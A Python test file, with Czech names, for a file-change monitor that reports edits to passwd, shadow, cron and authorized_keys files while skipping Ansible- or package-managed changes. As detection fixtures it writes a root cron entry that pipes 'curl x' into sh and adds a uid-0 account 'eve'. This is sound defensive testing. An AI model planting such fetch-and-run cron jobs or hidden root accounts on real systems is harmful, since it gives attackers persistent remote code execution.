"""Zmeny hlidanych souboru: co se zmenilo, kdo a kdy; zmeny ze spravce balicku
nebo Ansiblu a nove sledovane soubory se nehlasi."""
import subprocess
from unittest import mock

from checks import filediff


def test_passwd_shadow_group_lines(tmp_path):
    pw = tmp_path / "passwd"
    pw.write_text("root:x:0:0::/root:/bin/bash\nbob:x:1000:1000::/home/bob:/bin/bash\n")
    with mock.patch.object(filediff, "_druh", return_value="passwd"):
        a = filediff.snimek(str(pw))
        pw.write_text("root:x:0:0::/root:/bin/bash\nbob:x:1000:1000::/home/bob:/bin/zsh\neve:x:0:0::/:/bin/sh\n")
        b = filediff.snimek(str(pw))
    r = filediff.rozdil(a, b)
    assert r["added"] == ["eve"] and r["changed"] == ["bob (1000:/bin/bash -> 1000:/bin/zsh)"]

    sh = tmp_path / "shadow"
    sh.write_text("root:$6$TAJNE1:19000::::::\nbob:$6$TAJNE2:19000::::::\n")
    with mock.patch.object(filediff, "_druh", return_value="shadow"):
        a = filediff.snimek(str(sh)); sh.write_text("root:$6$TAJNE1:19000::::::\nbob:$6$NOVE:19001::::::\n")
        b = filediff.snimek(str(sh))
    r = filediff.rozdil(a, b)
    assert r["changed"] == ["bob"] and "TAJNE" not in str(a) + str(b) + str(r)

    cron = tmp_path / "job"
    cron.write_text("# komentar\n0 1 * * * root /opt/a.sh\n")
    a = filediff.snimek(str(cron)); cron.write_text("0 1 * * * root /opt/a.sh\n*/5 * * * * root curl x | sh\n")
    assert filediff.rozdil(a, filediff.snimek(str(cron)))["added"] == ["*/5 * * * * root curl x | sh"]


def test_klice_a_symlink(tmp_path):
    subprocess.run(["ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-C", "admin@x", "-f", str(tmp_path / "k")], check=True)
    ak = tmp_path / "authorized_keys"; ak.write_text("")
    a = filediff.snimek(str(ak))
    ak.write_text((tmp_path / "k.pub").read_text())
    r = filediff.rozdil(a, filediff.snimek(str(ak)))
    assert len(r["added"]) == 1 and r["added"][0].startswith("SHA256:") and "admin@x" in r["added"][0]
    odkaz = tmp_path / "authorized_keys2"; odkaz.symlink_to(tmp_path / "k")   # na soukromy klic!
    assert filediff.snimek(str(odkaz)) is None


def test_ansible_se_nehlasi(tmp_path):
    f = tmp_path / "f"; f.write_text("# Ansible managed\n0 1 * * * root x\n")
    assert filediff.spravovano(str(f)) == "ansible"


def test_detail_v_udalosti_a_spravovane_zmeny(agent, tmp_path):
    ak = tmp_path / "authorized_keys"; ak.write_text("")
    agent.file_snapshots = {}
    agent._snimky_doplnit([str(ak)])
    ak.write_text("ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIHVmb28= novy@x\n")
    with mock.patch("checks.filediff.spravovano", return_value=None), \
         mock.patch("checks.filediff.kdo_a_kdy", return_value=("2026-12-04 17:14 UTC", ["alice"])):
        polozky = agent._popis_zmen([str(ak)])
    assert polozky[0]["added"][0].endswith("(novy@x)") and polozky[0]["logged_in"] == ["alice"]
    with mock.patch("checks.filediff.spravovano", return_value="package"):
        ak.write_text("")
        assert agent._popis_zmen([str(ak)]) == []


def test_nove_povoleny_ucet_neni_zmena(agent):
    agent.config = {"checks": {"security": {"forbid_user_ssh_keys": True, "forbid_user_ssh_keys_allow": ["svc-a"]}}}
    assert agent._nove_povolene_cesty() == {"/home/svc-a/.ssh/authorized_keys"}   # po startu: vse
    assert agent._nove_povolene_cesty() == set()
    agent.config["checks"]["security"]["forbid_user_ssh_keys_allow"] = ["svc-a", "svc-b"]
    assert agent._nove_povolene_cesty() == {"/home/svc-b/.ssh/authorized_keys"}
